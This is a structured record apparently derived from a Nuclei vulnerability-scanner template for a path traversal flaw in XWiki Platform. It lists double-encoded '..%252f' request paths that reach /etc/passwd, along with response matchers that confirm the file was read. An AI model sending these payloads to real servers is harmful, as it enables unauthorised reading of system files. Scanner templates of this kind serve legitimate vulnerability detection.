# Slot: cf5a384e6a05cceb
## Domain
security/nuclei/high

## Invariant
XWiki Platform - Path Traversal

## Context
tags: cve, cve2026, xwiki, path-traversal, lfi, vkev
cwe: CWE-24
provenance: nuclei-templates/http/cves/2026/CVE-2026-34151.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}']
- mimic:http_request method=GET paths=['{{BaseURL}}/xwiki/bin/skin/..%252f/..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc/passwd', '{{BaseURL}}/bin/skin/..%252f/..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc/passwd']

## Gate
- dsl part=body values=["contains(body, 'xwiki')"] cond=and
- dsl part=body values=['status_code == 200', "regex('root:.*:0:0:', body)", "contains(content_type, 'application/octet-stream')"] cond=and

## Embedding
8dYMABXs9ArzAQLzE/wKCe8JCf8S+xjh9yAO6gDG//r2/gEB8f/8ERsS+wgM7vjzBQL+9v0F8QARCwYABwXQFhQP9fADCQP9+xIXAAbz/PT1A/f8CQ79EAsH/PgqBu36Be4Cf/ML5gIRBvTqAAETAh7fCPP7Du4RDPYbBAMMCw0CGgkG8wsABfruAPn3/wr/7xnyBQL1FA3f+/QLGAv1Cv/j+iwH3QQZ/e72/PrxAwjsD/4OAffrEBkJ7QQJ/vX+/QAFAwALB/QaB/MS1uTy5A0C9foD/foC+gYXCOb87Yvr5wrs6/4K9QUhDu7h9ggT8PkT9/Xk7fwEMwAC+A0TB+IPBggDCgL3Af7tB/D18hj9Ahj4DgL8A/729v8E+gQZBhHvJPYHEAH/ChTiBPn/CPz9//cG+/MUB/nu7u8J/6QBIQnz+h/p+g4DEwXz/Qop9wMB+QI9Af/96hALDOYAGg0FBhIRAOoDC/30/ecM/QD4CATeBRMVBPD17A7/DhL6

## Metadata
- source: marked
- severity: high
